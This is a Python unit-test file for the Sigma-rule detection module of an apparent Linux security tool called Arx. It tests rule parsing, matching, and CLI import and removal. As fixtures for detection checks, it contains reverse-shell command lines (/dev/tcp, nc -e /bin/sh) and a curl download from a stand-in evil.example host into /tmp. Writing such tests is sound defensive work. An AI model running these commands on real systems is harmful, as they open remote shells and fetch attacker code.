"""v0.1.0 · fase 5 · W11: reglas Sigma importadas (subconjunto, process_creation): solo avisan, nunca actúan.
Corre con:  python -m unittest discover -s tests
"""
import os

os.environ["ARX_LANG"] = "es"

import io  # noqa: E402
import json  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from pathlib import Path  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import config  # noqa: E402
from arx.export import schema  # noqa: E402
from arx.modules import response, sigma  # noqa: E402
import _fakeproc  # noqa: E402  (pids inventados: su /proc, simulado)

CURL = """title: Download to /tmp and pipe   # un comentario
id: 0b0b7a2c-0000-4000-8000-000000000001
status: experimental
description: |
    A web server downloading something into /tmp
    and running it.
logsource:
    product: linux
    category: process_creation
detection:
    selection_curl:
        Image|endswith:
            - '/curl'
            - '/wget'
        CommandLine|contains|all:
            - 'http'
            - '/tmp/'
    selection_parent:
        ParentImage|endswith: '/php-fpm8.2'
    filter:
        User: 'backup'
    condition: all of selection_* and not filter
level: critical
tags:
    - attack.execution
    - attack.t1105
"""
REVSHELL = """title: Bash reverse shell
id: rs-1
logsource: {category: process_creation, product: linux}
detection:
    selection:
        - CommandLine|contains: '/dev/tcp/'
        - CommandLine|re: 'nc(at)? .*-e /bin/(ba)?sh'
    keywords:
        - 'bash -i >&'
    condition: 1 of them
level: high
tags: [attack.t1059.004]
"""


def ev(exe="/usr/bin/curl", argv=("curl", "-o", "/tmp/x http://evil.example/x"), parent="/usr/sbin/php-fpm8.2",
       user="www-data"):
    return {"pid": 4242, "ppid": 1, "exe": exe, "argv": list(argv), "parent_exe": parent, "user": user,
            "unit": "php8.2-fpm.service", "parent_title": "php-fpm: pool www"}


class Yaml(unittest.TestCase):
    def test_what_rules_use(self):
        d = sigma.load_yaml(CURL)
        self.assertEqual(d["title"], "Download to /tmp and pipe")
        self.assertEqual(d["description"], "A web server downloading something into /tmp\nand running it.")
        self.assertEqual(d["detection"]["selection_curl"]["Image|endswith"], ["/curl", "/wget"])
        self.assertEqual(d["tags"], ["attack.execution", "attack.t1105"])
        r = sigma.load_yaml(REVSHELL)
        self.assertEqual(r["logsource"], {"category": "process_creation", "product": "linux"})
        self.assertEqual(r["detection"]["selection"], [{"CommandLine|contains": "/dev/tcp/"},
                                                       {"CommandLine|re": "nc(at)? .*-e /bin/(ba)?sh"}])
        self.assertEqual(r["tags"], ["attack.t1059.004"])

    def test_quotes_comments_and_escapes(self):
        d = sigma.load_yaml("a: 'it''s # not a comment'\nb: \"x\\\\y \\\"q\\\" ñ\"  # comment\nc: 22\nd: ~\n")
        self.assertEqual(d, {"a": "it's # not a comment", "b": 'x\\y "q" ñ', "c": 22, "d": None})

    def test_garbage_is_an_error_not_a_crash(self):
        for text in ("a: b\n  c: d\n", "just text\n"):
            with self.assertRaises(ValueError):
                sigma.load_yaml(text)


class Rules(unittest.TestCase):
    def test_all_of_with_not(self):
        r = sigma.Rule(sigma.load_yaml(CURL))
        self.assertEqual(r.level, "high")                          # «critical» se queda en alto
        self.assertEqual(r.techniques, ["T1105"])
        self.assertTrue(r.matches(sigma.process_event(ev())))
        self.assertTrue(r.matches(sigma.process_event(ev(exe="/USR/BIN/CURL"))))   # sin distinguir mayúsculas
        self.assertFalse(r.matches(sigma.process_event(ev(user="backup"))))        # el filtro
        self.assertFalse(r.matches(sigma.process_event(ev(parent="/usr/sbin/nginx"))))
        self.assertFalse(r.matches(sigma.process_event(ev(argv=("curl", "http://x/y")))))   # «all»: falta /tmp/

    def test_lists_regex_keywords_and_them(self):
        r = sigma.Rule(sigma.load_yaml(REVSHELL))
        for cmd in ("bash -c 'exec 5<>/dev/tcp/203.0.113.5/4444'", "nc 203.0.113.5 4444 -e /bin/sh",
                    "ncat x -e /bin/bash", "bash -i >& /dev/tcp/x/1 0>&1"):
            self.assertTrue(r.matches({"CommandLine": cmd, "Image": "/bin/bash"}), cmd)
        self.assertFalse(r.matches({"CommandLine": "ls -la /dev", "Image": "/bin/ls"}))

    def test_wildcards_nulls_and_cidr(self):
        rule = sigma.load_yaml("""title: t
logsource: {category: process_creation}
detection:
    a:
        Image: '/usr/*/python3.?'
        ParentImage: null
    b:
        Ip|cidr: '10.0.0.0/8'
    c:
        CommandLine: 'literal\\*star'
    condition: a or b or c
""")
        r = sigma.Rule(rule)
        self.assertTrue(r.matches({"Image": "/usr/bin/python3.9"}))
        self.assertFalse(r.matches({"Image": "/usr/bin/python3.9", "ParentImage": "/bin/sh"}))
        self.assertTrue(r.matches({"Ip": "10.1.2.3"}))
        self.assertFalse(r.matches({"Ip": "11.1.2.3"}))
        self.assertTrue(r.matches({"CommandLine": "literal*star"}))
        self.assertFalse(r.matches({"CommandLine": "literalXstar"}))

    def test_parentheses_and_precedence(self):
        f = sigma.compile_condition("a and (b or c) and not d", ["a", "b", "c", "d"])
        self.assertTrue(f({"a": True, "b": False, "c": True, "d": False}))
        self.assertFalse(f({"a": True, "b": False, "c": False, "d": False}))
        g = sigma.compile_condition("a or b and c", ["a", "b", "c"])     # «and» antes que «or»
        self.assertTrue(g({"a": True, "b": False, "c": False}))

    def test_what_is_refused_and_why(self):
        base = "title: t\nlogsource: {category: process_creation, product: linux}\ndetection:\n    s:\n        Image: x\n"
        cases = {
            base + "    condition: s | count() > 5\n": "aggregations",
            base.replace("process_creation", "network_connection") + "    condition: s\n": "network_connection",
            base.replace("product: linux", "product: windows") + "    condition: s\n": "windows",
            base.replace("Image: x", "Image|base64offset: x") + "    condition: s\n": "base64offset",
            base + "    condition: s and missing\n": "missing",
            base: "condition",
            "logsource: {category: process_creation}\ndetection: {s: {Image: x}, condition: s}\n": "title",
        }
        for text, why in cases.items():
            with self.assertRaises(ValueError) as cm:
                sigma.Rule(sigma.load_yaml(text))
            self.assertIn(why, str(cm.exception))


@_fakeproc.isolated
class Store(unittest.TestCase):
    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(self.tmp, "s")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(self.tmp, "c")
        self.src = Path(self.tmp) / "rules"
        self.src.mkdir()
        (self.src / "curl.yml").write_text(CURL)
        (self.src / "rs.yaml").write_text(REVSHELL)
        (self.src / "bad.yml").write_text("title: bad\nlogsource: {category: file_event}\ndetection: {s: {a: b}, condition: s}\n")

    def run_cli(self, *argv, word=None):
        from arx import cli
        out = io.StringIO()
        with mock.patch("sys.stdout", out), mock.patch("arx.config.read_word", lambda prompt="": word or ""):
            rc = cli.main(list(argv))
        return rc, out.getvalue()

    def test_import_evaluate_and_remove(self):
        rc, out = self.run_cli("sigma", "import", str(self.src))
        self.assertEqual(rc, 0, out)
        self.assertIn("2 importadas, 1 rechazadas", out)
        self.assertIn("file_event", out)
        found = sigma.evaluate("process_creation", [ev(), ev(), ev(exe="/bin/bash", argv=("bash", "-i", ">& /dev/tcp/x/1"))])
        self.assertEqual(sorted(f["target"]["rule"] for f in found), ["0b0b7a2c-0000-4000-8000-000000000001", "rs-1"])
        curl = next(f for f in found if f["target"]["rule"].startswith("0b0b"))
        self.assertEqual(curl["sev"], "high")
        self.assertEqual([t["id"] for t in schema.event_of({"kind": "incident", "finding_kind": "sigma",
                                                            "sev": "high", "target": curl["target"]})["mitre"]],
                         ["T1105"])
        with mock.patch.object(response, "record", lambda e: None), \
                mock.patch.object(response, "_is_linux_root", lambda: False):
            o = response.handle(curl, enforce=True, cfg={})
        self.assertEqual(o["tier"], 0)                              # solo avisa, aunque Arx esté en --enforce
        config.save_config({"auth_word": config.hash_word("palabra")})
        rc, _ = self.run_cli("sigma", "rm", "rs-1", word="mal")
        self.assertEqual(rc, 1)
        rc, _ = self.run_cli("sigma", "rm", "rs-1", word="palabra")
        self.assertEqual(rc, 0)
        self.assertEqual([r.id for r in sigma.load_rules()], ["0b0b7a2c-0000-4000-8000-000000000001"])

    def test_removing_asks_with_the_whole_order(self):
        """El pase (y lo que queda apuntado) dice qué regla se quita."""
        from arx import accounts
        self.assertEqual(self.run_cli("sigma", "import", str(self.src))[0], 0)
        asked = []
        with mock.patch.object(accounts, "authorize_creds", lambda perm, action: asked.append((perm, action))):
            self.assertEqual(self.run_cli("sigma", "rm", "rs-1")[0], 1)
        self.assertEqual(asked, [("configure", "sigma rm rs-1")])

    def test_test_command(self):
        e = Path(self.tmp) / "e.json"
        e.write_text(json.dumps({"Image": "/bin/bash", "CommandLine": "bash -i >& /dev/tcp/1.2.3.4/1 0>&1"}))
        rc, out = self.run_cli("sigma", "test", str(self.src / "rs.yaml"), str(e))
        self.assertEqual(rc, 0, out)
        self.assertIn("casa", out)


if __name__ == "__main__":
    unittest.main()
